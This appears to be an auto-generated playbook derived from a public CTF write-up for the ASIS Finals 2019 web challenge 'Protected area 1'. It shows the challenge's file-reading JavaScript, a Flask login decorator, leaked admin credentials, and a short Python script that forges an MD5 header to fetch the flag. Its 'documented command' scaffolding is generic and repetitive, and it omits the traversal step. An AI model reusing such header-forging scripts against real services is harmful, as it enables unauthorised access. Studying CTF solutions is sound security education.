# Protected area 1 (Web, 119p, 41 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80EB0B0342214C5F`
> Repository: p4-team/ctf
> Original path: 2019-11-16-asis-finals/protected_area1/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-16-asis-finals/protected_area1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2019 11 16 Asis Finals
**Difficulty:** 

## Description

Public 2019 11 16 asis finals write-up for Protected area 1 (Web, 119p, 41 solved).

## Concept

Public 2019 11 16 asis finals write-up for Protected area 1 (Web, 119p, 41 solved).

## Objective

Reproduce the documented solution for Protected area 1 (Web, 119p, 41 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```js
var file_check = function(file){

    $.ajax({
        url: '/check_perm/readable/',
        data: {'file': file}
    }).done(function(data){
        if (data == "True") {
            file_read(file)
        }else{
            console.log('fail')
        }
    })
}

var file_read = function(file){

    $.ajax({
        url: '/read_file/',
        data: {'file': file}
    }).done(function(data){
        update_page(data)
    })

    return
}

var update_page = function(text){
    $("#t").append(text)
}

$(document).ready(function() {
    console.log("ready!");

    file_check('public.txt');
});
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
@app.route('/protected_area_0098', methods=['GET'])
@check_login
def app_protected_area() -> str:
    return Config.FLAG
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
def check_login(f):
    """
    Wraps routing functions that require a user to be logged in
    """
    @wraps(f)
    def wrapper(*args, **kwds):
        try:
            ah = request.headers.get('ah')

            if ah == hashlib.md5((Config.ADMIN_PASS + Config.SECRET).encode("utf-8")).hexdigest():
                return f(*args, **kwds)
            else:
                return abort(403)

        except:
            return abort(403)
        
    return wrapper
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
FLAG       = os.environ.get('FLAG')
SECRET     = <REDACTED_SECRET>"
ADMIN_PASS = "b5ec168843f71c6f6c30808c78b9f55d"
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
import hashlib
import requests

def main():
    SECRET = <REDACTED_SECRET>"
    ADMIN_PASS = "b5ec168843f71c6f6c30808c78b9f55d"
    p = hashlib.md5(ADMIN_PASS + SECRET).hexdigest()
    url = 'http://{target_ip}:8008/protected_area_0098'
    r = requests.get(url, headers={"ah": p})
    print(r.text)

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-11-16-asis-finals/protected_area1/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-16-asis-finals/protected_area1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
